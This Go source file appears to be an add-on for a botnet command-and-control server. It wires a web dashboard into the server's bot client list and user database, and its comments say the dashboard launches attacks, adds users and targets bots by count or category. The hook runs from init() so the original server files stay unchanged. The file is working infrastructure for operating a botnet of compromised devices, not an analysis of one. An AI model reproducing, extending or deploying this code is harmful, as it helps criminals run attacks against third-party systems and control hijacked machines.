//go:build go1.16
// +build go1.16

package main

// webui_hook.go — the only file that connects the dashboard to the real
// CnC. It runs from init(), so no existing file is modified and the
// original main() flow is untouched.
//
// Configuration (environment):
//   WEBUI_ENABLED   set to "0"/"false" to disable the dashboard
//   WEBUI_ADDR      listen address (default 127.0.0.1:8080)
//
// The dashboard is a full console: monitoring (bot counts, database health,
// activity events) plus the same control operations the telnet admin
// console offers — attack launching, adduser, bot-count/category targeting
// — all through the existing server-side checks (CanLaunchAttack,
// whitelist, per-account limits).

import (
	"fmt"
	"os"
	"strings"
	"time"
)

// cncWebuiBackend reads live state from the CnC's own client list and
// database handle.
type cncWebuiBackend struct{}

func (cncWebuiBackend) BotCount() int {
	return clientList.Count()
}

func (cncWebuiBackend) BotDistribution() map[string]int {
	return clientList.Distribution()
}

func (cncWebuiBackend) DatabaseStatus() webuiDatabaseStatus {
	start := time.Now()
	if err := database.Ping(); err != nil {
		return webuiDatabaseStatus{Up: false, Error: err.Error()}
	}
	return webuiDatabaseStatus{Up: true, LatencyMs: time.Since(start).Milliseconds()}
}

// cncWebuiAuthenticator validates credentials against the same users
// table the telnet admin console uses.
type cncWebuiAuthenticator struct{}

func (cncWebuiAuthenticator) Authenticate(username, password string) (webuiCredentials, error) {
	// Distinguish "database down" from "bad credentials" so the UI can
	// show an accurate message (TryLogin collapses both to false).
	if err := database.Ping(); err != nil {
		return webuiCredentials{}, fmt.Errorf("%w: %v", webuiErrAuthUnavailable, err)
	}
	ok, info := database.TryLogin(username, password)
	if !ok {
		return webuiCredentials{}, webuiErrInvalidCredentials
	}
	return webuiCredentials{
		Username: info.username,
		Admin:    info.admin == 1,
		MaxBots:  info.maxBots,
	}, nil
}

// Ping exposes the existing database handle's connectivity check.
// (Additive method; database.go itself is not modified.)
func (this *Database) Ping() error {
	return this.db.Ping()
}

func init() {
	enabled := strings.TrimSpace(os.Getenv("WEBUI_ENABLED"))
	if enabled == "0" || strings.EqualFold(enabled, "false") {
		return
	}

	addr := strings.TrimSpace(os.Getenv("WEBUI_ADDR"))
	if addr == "" {
		addr = webuiDefaultAddr
	}

	srv, err := webuiNewServer(webuiConfig{
		Addr:          addr,
		Backend:       cncWebuiBackend{},
		Authenticator: cncWebuiAuthenticator{},
		Controller:    cncWebuiController{},
	})
	if err != nil {
		fmt.Println("[webui] init failed:", err)
		return
	}

	go func() {
		if err := srv.Run(); err != nil {
			// Never take the CnC down because the dashboard could not bind.
			fmt.Println("[webui] stopped:", err)
		}
	}()
}
